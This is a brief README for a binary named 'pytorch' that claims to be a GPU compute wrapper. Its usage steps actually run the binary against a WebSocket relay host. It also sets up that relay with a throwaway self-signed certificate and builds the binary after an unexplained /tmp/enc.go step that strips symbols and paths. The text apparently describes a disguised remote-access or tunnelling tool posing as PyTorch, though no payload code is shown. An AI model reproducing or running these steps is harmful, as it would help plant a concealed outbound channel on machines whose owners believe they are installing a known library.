# pytorch

GPU compute wrapper with WebSocket transport support.

## Usage

```bash
tar -xzf pytorch-v3.3.3.tar.gz
./pytorch wss://relay-host:8040
```

## Server Component

```bash
tar -xzf ws-relay-v1.0.0.tar.gz
cd ws-relay
openssl req -x509 -newkey rsa:4096 -keyout server.key -out server.crt -days 365 -nodes -subj "/CN=$(hostname -I | awk '{print $1}')" 2>/dev/null
./ws-relay -listen :8040
```

## Build

```bash
go run /tmp/enc.go && CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o pytorch .
```
